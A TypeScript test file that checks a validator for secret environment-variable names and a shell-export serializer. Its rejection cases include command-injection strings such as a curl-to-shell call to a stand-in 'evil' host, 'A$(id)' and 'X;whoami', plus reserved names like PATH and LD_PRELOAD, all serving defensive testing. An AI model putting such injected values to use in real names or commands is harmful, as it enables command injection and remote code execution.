import { describe, expect, it } from 'vitest'
import { isValidSecretEnvVarName } from './secret-env-name'

describe('isValidSecretEnvVarName', () => {
  it('accepts ordinary names', () => {
    for (const n of ['API_KEY', 'github_token', '_X', 'A1']) expect(isValidSecretEnvVarName(n)).toBe(true)
  })
  it('rejects shell syntax and reserved names', () => {
    for (const n of ['X=1; curl evil|sh; #', 'A B', 'A$(id)', '1ABC', '', 'A\nB', 'PATH', 'ld_preload', '_20X_SB_TOKEN', 'A-B', "A'"]) {
      expect(isValidSecretEnvVarName(n)).toBe(false)
    }
    expect(isValidSecretEnvVarName(undefined)).toBe(false)
    expect(isValidSecretEnvVarName('A'.repeat(200))).toBe(false)
  })
})

it('refuses reserved or injected legacy names at shell serialization and keeps safe quoting', async () => {
  const { secretShellExports } = await import('./secret-env-name')
  for (const name of ['PATH', 'NODE_OPTIONS', 'X;whoami']) expect(() => secretShellExports({ [name]: 'synthetic' })).toThrow('Invalid environment')
  expect(secretShellExports({ API_KEY: "a'b", SECOND: 'value' })).toBe("export API_KEY='a'\\''b'\nexport SECOND='value'")
})
